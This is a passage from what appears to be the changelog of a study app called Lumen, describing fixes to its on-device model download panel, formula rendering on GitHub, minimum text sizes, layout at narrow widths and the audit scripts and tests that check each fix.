what is code and what is text with the note; `src/lib/noteLines.test.mjs` does
so with 2,000 random notes, and times notes of 1 MB;
`LUMEN_PHONE_AI_UI_CASES=without-model npm run audit:phone-ai-ui` covers the
states, the app's own lessons, a blocked index, a note with a script in it, odd
questions, axe and the sizes at 320, 390 and 1440 px.

**On-device Lite says plainly what it needs.** The panel with the download
filled a phone's first screen and hid the welcome under the question box; at
1440×900 it pushed the box off the screen. While a download would be needed, its
approval and button now sit behind one closed line, "Want written answers,
quizzes or flashcards? Load a small model (about 710 MB)". Turning the phone
closes nothing that was opened, and the panel stays the same element, because
drawing it anew would end a download. It says to stay on the page until the
download has finished. The mode and the grounding appear once a model is loaded:
they shape its answers, and finding passages uses neither. Without a scroll a
first visit shows the welcome at 390×844, and the whole question box as well at
1440×900 and 1280×720. "Built with Llama" stands in the panel in every state. A
browser that can't run the model gets a plain note instead of a red alert, with
the reasons behind "Why not?", and finds passages like any other.
The note and the badge name what is missing: the browser's support, the device's
memory or free storage, in that order; only an iPhone or iPad is told to update
Safari. The card on Mac local promises only what holds in every browser. The
cases are in `LUMEN_PHONE_AI_UI_CASES=without-model npm run audit:phone-ai-ui`
and `src/lib/phoneLocalAi.test.mjs`.

## Bugs reproduced on 2027-01-01: formulas that GitHub takes apart

- GitHub removes MathML, so the 250 formulas of Part 1 arrived there as plain
  letters, without their fraction bars. They are now written in Unicode with
  `<sub>` and `<sup>`, as in most of Parts 2 to 23. `audit:notes` rejects MathML in the
  notes and a `<sub>` or `<sup>` that is not closed in its line. `audit:visual`
  reads one formula of chapter 1 at 402 px and one of chapter 4 at 320 px, and
  checks that MathML in a learner's own or edited text is still drawn.
- Eight lines of quoted formulas, in six Parts, began with "+ ". Each became a
  list item and lost its sign, on GitHub and in the app. `audit:notes` rejects
  such a line after a formula; a list in a quote stays allowed.
- `has:formula` found two of the nine files of Part 1, and no note of your own
  with MathML. `audit:unit` checks both.

## Plain words and readable sizes, checked on 2027-01-01

Opened at 320, 390 and 1440 px in the light and dark themes, and at 390 px with
200% text.

**Nothing to read is smaller than 12px.** 234 sizes in the stylesheets came to
less, down to 7.7px, and 23 more in On-device Lite's own two.
`src/lib/typeFloor.test.mjs` works out every size in `src/**/*.css` at the
smallest reading size. `audit:a11y` measures the visible text of every screen
and state it scans, in each theme, and visits them at 320 px too. The maths of a
formula and the words in a drawing scale with the whole and are left out by name.

**Names that share a row don't touch.** Three rows had no room for the larger
size: at 320 px and with 200% text "Notebook" ran to the edge of the bottom bar,
"Highlight" and "Clip" stood together as one word, and the icons of the tabs
beside a lecture were squeezed to dots. `audit:navigation` measures the three
rows on five screens. With 200% text the names of the two tutors were cut to "Mac
lo…" and "On-de…", and in On-device Lite's Options sheet one line lay over the
next, at 320×568 with normal text as well;
`LUMEN_PHONE_AI_UI_CASES=chat-fit npm run audit:phone-ai-ui` checks both.

**A learner's documents have one name and one count.** The notebook counted
archived documents that its list leaves out, and the library without a filter
listed them as well. Now they leave the lists and the counts of documents on
Home, in the notebook and in the library, until a search or the archive shows
them. `audit:navigation` reads the name and the count on these screens and in
the reader, and `src/lib/radioKeys.test.mjs` covers the arrow keys in groups of
options.

**The editor closes where you were reading.** After closing it half-way down a
lecture, the next Tab went back to the top of the page, and its preview had no
button to close it. `audit:navigation` closes both by keyboard.

**What is done or gone stays so.** A finished lecture still named the minutes
left, a reset one was "Done" again with the next scroll, and a deck that started
over kept the search and the archive of the old one, which hid its first card.
`audit:navigation` goes through all three. An unchanged question about a lecture
was kept as if the learner had written it; `audit:ai-ui` asks about a second
lecture and about an excerpt after it.

**Markdown's two lowest headings are 12px at least.** In a card, and in a
document at the smallest text size, they went down to 8px. `audit:navigation`
opens both with such headings.

**The two fields of the study goal stay on the screen.** At 360 px with 200% text
they ran 8 px past the edge where the letters are wider than on a Mac, as on
GitHub's machines. `audit:responsive` found it there.
